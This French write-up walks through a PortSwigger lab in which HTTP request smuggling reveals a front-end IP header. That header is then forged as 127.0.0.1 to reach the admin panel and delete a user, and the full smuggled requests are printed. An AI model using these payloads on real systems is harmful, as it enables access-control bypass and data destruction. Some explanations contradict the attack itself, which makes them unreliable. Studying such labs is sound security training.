---
icon: right-left
---

# Découverte de la réécriture par le front-end

### Exploiting HTTP request smuggling to reveal front-end request rewriting

{% embed url="https://portswigger.net/web-security/request-smuggling/exploiting/lab-reveal-front-end-request-rewriting" %}

Le site repose sur un serveur front-end et un serveur back-end. Le front-end **n’accepte pas le chunked encoding**.\
L’accès au panneau d’administration _/admin_ est réservé aux utilisateurs provenant de **127.0.0.1**.\
Avant de transmettre les requêtes au back-end, le front-end **ajoute un en-tête personnalisé contenant l’adresse IP du client**. Ce comportement ressemble au classique _X-Forwarded-For_, mais le nom de l’en-tête est différent.

L’objectif est double :

1. **Détourner une requête** pour révéler le nom de cet en-tête ajouté par le front-end.
2. **Envoyer une requête smuggled** contenant cet en-tête, en le forçant à la valeur _127.0.0.1_, afin d’accéder au panneau d’administration et supprimer l’utilisateur _carlos_.

<figure><img src="../../.gitbook/assets/{91212479-6A08-491A-B08C-F60414F719F0}.png" alt=""><figcaption></figcaption></figure>

#### **Analyse du comportement**

* Le champ envoyé dans le paramètre _search_ est renvoyé dans la réponse, montrant qu’on peut l’utiliser pour observer les effets de nos injections.
* En envoyant :

```http
Content-Length: 5
Transfer-Encoding: chunked

0


```

la requête est traitée sans erreur (200 OK), ce qui confirme que **le front-end interprète Content-Length**, alors que **le back-end ignore Transfer-Encoding**.

* Lorsqu’on smuggle une requête POST additionnelle :

```http
Content-Length: 55
Transfer-Encoding: chunked

0

POST / HTTP/1.1
Content-Length: 13

search=test
```

les octets excédentaires (ici “PO”) sont reflétés, ce qui démontre que le back-end a bien reçu la requête smuggled.

* En augmentant le Content-Length à 125, la réponse expose l’en-tête ajouté par le front-end.\
  Cet en-tête est :

```http
Content-Length: 125
```

<figure><img src="../../.gitbook/assets/{A30B5885-5ECA-440E-81B5-47A7896CDD3A}.png" alt=""><figcaption></figcaption></figure>

<sub>X-KwWCmS-Ip</sub>

<figure><img src="../../.gitbook/assets/{C1551558-F2C6-4118-83E5-CE6AAF1E6933}.png" alt=""><figcaption></figcaption></figure>

#### **Accès au panneau d’administration**

En forgeant une requête smuggled qui inclut cet en-tête forcé à **127.0.0.1**, on obtient l’accès à _/admin_ :

```http
POST / HTTP/1.1
Host: 0a740022030a5b81820ebfb900ae0054.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 85
Transfer-Encoding: chunked

0

POST /admin HTTP/1.1
X-KwWCmS-Ip: 127.0.0.1
Content-Length: 13

search=test
```

<figure><img src="../../.gitbook/assets/{DBE4809D-7FB7-4EA5-A709-436F0FBE375C}.png" alt=""><figcaption></figcaption></figure>

#### **Suppression de l’utilisateur carlos**

Une seconde requête smuggled permet d’appeler directement l’endpoint de suppression :

```http
POST / HTTP/1.1
Host: 0a740022030a5b81820ebfb900ae0054.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 107
Transfer-Encoding: chunked

0

POST /admin/delete?username=carlos HTTP/1.1
X-KwWCmS-Ip: 127.0.0.1
Content-Length: 13

search=test
```

L’utilisateur _carlos_ est alors supprimé via le back-end, en se faisant passer pour une requête interne autorisée.
